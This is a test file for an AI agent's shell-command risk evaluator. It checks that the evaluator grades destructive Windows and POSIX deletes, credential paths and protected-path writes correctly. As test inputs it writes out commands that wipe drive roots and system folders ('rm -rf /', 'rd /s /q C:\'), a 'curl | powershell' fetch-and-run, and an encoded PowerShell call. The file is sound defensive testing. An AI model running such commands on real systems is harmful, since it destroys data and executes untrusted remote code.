import { describe, it, expect, beforeAll } from 'vitest';

import {
  parseShellCommand,
  initShellParser,
  isShellParserReady,
} from '@octopi-agent/engine/harness/governance/security/shell-parser.js';
import {
  evaluateShellCommand,
  evaluateNonShellTool,
  resetSecurityPathCache,
  detectCatastrophicRecursiveDelete,
} from '@octopi-agent/engine/harness/governance/security/risk-evaluator.js';
import type { ToolCall } from '@octopi-agent/core/types.js';

// Windows 契约在 tree-sitter 主引擎下断言（引擎缺失=交付缺陷，不允许静默降级跑绿）
beforeAll(async () => {
  await initShellParser();
  expect(isShellParserReady()).toBe(true);
});

function tc(name: string, args: Record<string, unknown>): ToolCall {
  return { id: '1', name, arguments: args } as ToolCall;
}

/**
 * Windows 安全回归 — 真实单反斜杠路径（不要写成 JS 转义后的 \\）
 * 覆盖审查 P0/P1：tokenizer、盘符根、前缀绕过、cmd/PS 内联、删除命令。
 */
describe('Windows security regression', () => {
  const cwd = '/Users/me/project';

  describe('tokenizer preserves Windows paths', () => {
    it('keeps C:\\Windows\\System32 intact', () => {
      const parsed = parseShellCommand('rm -rf C:\\Windows\\System32');
      expect(parsed.segments[0].args).toContain('C:\\Windows\\System32');
      expect(parsed.segments[0].args).not.toContain('C:WindowsSystem32');
    });

    it('keeps UNC paths', () => {
      const parsed = parseShellCommand('rm -rf \\\\server\\share\\data');
      expect(parsed.segments[0].args).toContain('\\\\server\\share\\data');
    });

    it('still escapes bash metacharacters', () => {
      const parsed = parseShellCommand('echo foo\\ bar');
      expect(parsed.segments[0].args).toContain('foo bar');
    });
  });

  describe('drive roots and protected paths', () => {
    it('rm -rf C:\\Windows\\System32 → critical', () => {
      const risk = evaluateShellCommand('rm -rf C:\\Windows\\System32', cwd);
      expect(risk.level).toBe('critical');
    });

    it('rm -rf C:\\ → critical (drive root)', () => {
      const risk = evaluateShellCommand('rm -rf C:\\', cwd);
      expect(risk.level).toBe('critical');
    });

    it('rm -rf D:\\ → critical (drive root)', () => {
      const risk = evaluateShellCommand('rm -rf D:\\', cwd);
      expect(risk.level).toBe('critical');
    });

    it('rm -rf C:/Windows/System32 (forward slashes) → critical', () => {
      const risk = evaluateShellCommand('rm -rf C:/Windows/System32', cwd);
      expect(risk.level).toBe('critical');
    });
  });

  describe('cwd prefix bypass (project vs project-evil)', () => {
    it('project-evil is not treated as inside project', () => {
      const risk = evaluateShellCommand('rm -rf /Users/me/project-evil/x', cwd);
      expect(risk.level).not.toBe('low');
      // normal absolute path outside cwd → medium (recursive) or higher
      expect(['medium', 'high', 'critical']).toContain(risk.level);
    });

    it('projectX is not treated as inside project', () => {
      const risk = evaluateShellCommand('rm -rf /Users/me/projectX', cwd);
      expect(risk.level).not.toBe('low');
    });

    it('true project subpath remains low', () => {
      const risk = evaluateShellCommand('rm -rf /Users/me/project/sub', cwd);
      expect(risk.level).toBe('low');
    });

    it('Windows project-evil bypass', () => {
      const winCwd = 'C:\\Users\\me\\project';
      const risk = evaluateShellCommand('del /s /q C:\\Users\\me\\project-evil\\x', winCwd);
      // del is delete; project-evil not under project → not safe/low from cwd
      expect(risk.level).not.toBe('low');
    });
  });

  describe('cmd / start are not broken wrappers', () => {
    it('cmd /c keeps cmd as command and flags inline code', () => {
      const parsed = parseShellCommand('cmd /c echo hello');
      expect(parsed.segments[0].command).toBe('cmd');
      expect(parsed.hasInlineCode).toBe(true);
      const risk = evaluateShellCommand('cmd /c echo hello', cwd);
      // 载荷 echo hello 无危险模式 → medium（不再一刀切 high）
      expect(risk.level).toBe('medium');
    });

    it('start is not unwrapped to /b', () => {
      const parsed = parseShellCommand('start /b calc.exe');
      expect(parsed.segments[0].command).toBe('start');
      expect(parsed.segments[0].command).not.toBe('/b');
    });
  });

  describe('PowerShell inline code', () => {
    it('powershell -Command with destructive payload → high', () => {
      const parsed = parseShellCommand('powershell -Command "Remove-Item -Recurse C:\\Windows"');
      expect(parsed.hasInlineCode).toBe(true);
      const risk = evaluateShellCommand(
        'powershell -Command "Remove-Item -Recurse C:\\Windows"',
        cwd,
      );
      // Remove-Item + 系统路径 → 危险模式抬升
      expect(risk.level === 'high' || risk.level === 'critical').toBe(true);
    });

    it('pwsh -EncodedCommand → high (uninspectable)', () => {
      const parsed = parseShellCommand('pwsh -EncodedCommand AAAA');
      expect(parsed.hasInlineCode).toBe(true);
      const risk = evaluateShellCommand('pwsh -EncodedCommand AAAA', cwd);
      expect(risk.level).toBe('high');
    });

    it('curl | powershell still high', () => {
      const risk = evaluateShellCommand('curl http://x | powershell', cwd);
      expect(risk.level).toBe('high');
    });
  });

  describe('Windows delete commands', () => {
    it('del on protected path → critical', () => {
      const risk = evaluateShellCommand('del /s /q C:\\Windows\\System32\\config', cwd);
      expect(risk.level).toBe('critical');
    });

    it('Remove-Item -Recurse on protected → high/critical', () => {
      const risk = evaluateShellCommand(
        'Remove-Item -Recurse "C:\\Program Files\\App"',
        cwd,
      );
      expect(['high', 'critical']).toContain(risk.level);
    });

    it('rd on drive root → critical', () => {
      const risk = evaluateShellCommand('rd /s /q C:\\', cwd);
      expect(risk.level).toBe('critical');
    });
  });

  describe('catastrophic recursive delete hard boundary (Windows)', () => {
    it('rd /s drive root → hit', () => {
      expect(detectCatastrophicRecursiveDelete('rd /s /q C:\\')).toContain('C:\\');
    });

    it('del /s protected → hit', () => {
      expect(detectCatastrophicRecursiveDelete('del /s /q C:\\Windows\\System32')).not.toBeNull();
    });

    it('Remove-Item -Recurse protected → hit', () => {
      expect(detectCatastrophicRecursiveDelete('Remove-Item -Recurse C:\\Windows')).not.toBeNull();
      expect(detectCatastrophicRecursiveDelete('Remove-Item -Recurse:$true C:\\Windows')).not.toBeNull();
    });

    it('ri -r drive root → hit', () => {
      expect(detectCatastrophicRecursiveDelete('ri -r C:\\')).not.toBeNull();
    });

    it('root globs and // prefix still hit', () => {
      expect(detectCatastrophicRecursiveDelete('rm -rf /*')).not.toBeNull();
      expect(detectCatastrophicRecursiveDelete('rm -rf C:\\*')).not.toBeNull();
      expect(detectCatastrophicRecursiveDelete('rm -rf //usr')).not.toBeNull();
    });

    it('background & hides rm no longer', () => {
      expect(detectCatastrophicRecursiveDelete('true & rm -rf /')).not.toBeNull();
    });

    it('cmd /c rd inline → hit', () => {
      expect(detectCatastrophicRecursiveDelete('cmd /c rd /s /q C:\\')).not.toBeNull();
    });

    it('non-recursive del of single protected file is not hard-boundary recursive delete', () => {
      // 单文件删除仍由 RiskPolicy 分档；硬边界只上收「递归删树」
      expect(detectCatastrophicRecursiveDelete('del C:\\Windows\\System32\\drivers\\etc\\hosts')).toBeNull();
    });
  });

  describe('credential path segments', () => {
    it('.ssh directory is sensitive', () => {
      const risk = evaluateShellCommand('rm -rf /home/user/.ssh', cwd);
      expect(risk.level).toBe('high');
    });

    it('.sshrc is NOT treated as .ssh', () => {
      const risk = evaluateShellCommand('rm -f /home/user/.sshrc', cwd);
      // not sensitive from .ssh false positive; non-recursive delete of normal → low
      expect(risk.level).not.toBe('high');
      expect(risk.level).not.toBe('critical');
    });
  });

  describe('POSIX paths still work', () => {
    it('rm -rf /tmp/old → low', () => {
      const risk = evaluateShellCommand('rm -rf /tmp/old', cwd);
      expect(risk.level).toBe('low');
    });

    it('rm -rf /usr → critical', () => {
      const risk = evaluateShellCommand('rm -rf /usr', cwd);
      expect(risk.level).toBe('critical');
    });

    it('rm -rf / → critical', () => {
      const risk = evaluateShellCommand('rm -rf /', cwd);
      expect(risk.level).toBe('critical');
    });
  });

  describe('TEMP before PROTECTED (P1-1)', () => {
    it('C:\\Windows\\Temp\\x is safe, not protected', () => {
      const risk = evaluateShellCommand('rm -rf C:\\Windows\\Temp\\x', cwd);
      expect(risk.level).toBe('low');
    });

    it('del under C:\\Windows\\Temp is low', () => {
      const risk = evaluateShellCommand('del /s /q C:\\Windows\\Temp\\cache', cwd);
      expect(risk.level).toBe('low');
    });

    it('C:\\Windows\\System32 remains protected', () => {
      const risk = evaluateShellCommand('rm -rf C:\\Windows\\System32', cwd);
      expect(risk.level).toBe('critical');
    });
  });

  describe('file tools coverage (P1-2)', () => {
    it('file_edit on protected path → critical', () => {
      const risk = evaluateNonShellTool(tc('file_edit', { path: 'C:\\Windows\\evil' }));
      expect(risk.level).toBe('critical');
    });

    it('file_edit on .ssh → high', () => {
      const risk = evaluateNonShellTool(tc('file_edit', { path: 'C:\\Users\\me\\.ssh\\id_rsa' }));
      expect(risk.level).toBe('high');
    });

    it('file_read on protected → medium (SEC-12 方向①，与 shell 读统一)', () => {
      const risk = evaluateNonShellTool(tc('file_read', { path: 'C:\\Windows\\evil' }));
      expect(risk.level).toBe('medium');
    });

    it('file_list on protected → medium (SEC-12 方向①)', () => {
      const risk = evaluateNonShellTool(tc('file_list', { path: 'C:\\Windows' }));
      expect(risk.level).toBe('medium');
    });

    it('file_search on protected → medium (SEC-12 方向①)', () => {
      const risk = evaluateNonShellTool(tc('file_search', { path: 'C:\\Windows', pattern: 'x' }));
      expect(risk.level).toBe('medium');
    });

    it('file_write on protected → critical', () => {
      const risk = evaluateNonShellTool(tc('file_write', { path: 'C:\\Windows\\evil' }));
      expect(risk.level).toBe('critical');
    });

    it('legacy edit alias still critical', () => {
      const risk = evaluateNonShellTool(tc('edit', { path: 'C:\\Windows\\evil' }));
      expect(risk.level).toBe('critical');
    });
  });

  describe('write commands evaluate targets (P1-3)', () => {
    it('set-content on protected → critical', () => {
      const risk = evaluateShellCommand('set-content C:\\Windows\\evil.ps1', cwd);
      expect(risk.level).toBe('critical');
    });

    it('mkdir on protected → critical', () => {
      const risk = evaluateShellCommand('mkdir C:\\Windows\\foo', cwd);
      expect(risk.level).toBe('critical');
    });

    it('touch /etc/evil → critical', () => {
      const risk = evaluateShellCommand('touch /etc/evil', cwd);
      expect(risk.level).toBe('critical');
    });

    it('mkdir under project remains low', () => {
      const risk = evaluateShellCommand('mkdir /Users/me/project/sub', cwd);
      expect(risk.level).toBe('low');
    });
  });

  describe('unquoted Program Files merge (P2)', () => {
    it('del C:\\Program Files\\App\\x.exe merges and flags protected', () => {
      const parsed = parseShellCommand('del C:\\Program Files\\App\\x.exe');
      expect(parsed.segments[0].args).toContain('C:\\Program Files\\App\\x.exe');
      const risk = evaluateShellCommand('del C:\\Program Files\\App\\x.exe', cwd);
      expect(risk.level).toBe('critical');
    });

    it('does not merge cp source dest when dest has backslash but source has extension', () => {
      const parsed = parseShellCommand('cp C:\\data.txt backup\\old');
      // data.txt has extension → no merge
      expect(parsed.segments[0].args).toContain('C:\\data.txt');
      expect(parsed.segments[0].args).toContain('backup\\old');
    });
  });

  describe('path cache reset', () => {
    it('resetSecurityPathCache is callable', () => {
      resetSecurityPathCache();
      const risk = evaluateShellCommand('rm -rf C:\\Windows\\System32', cwd);
      expect(risk.level).toBe('critical');
    });
  });
});
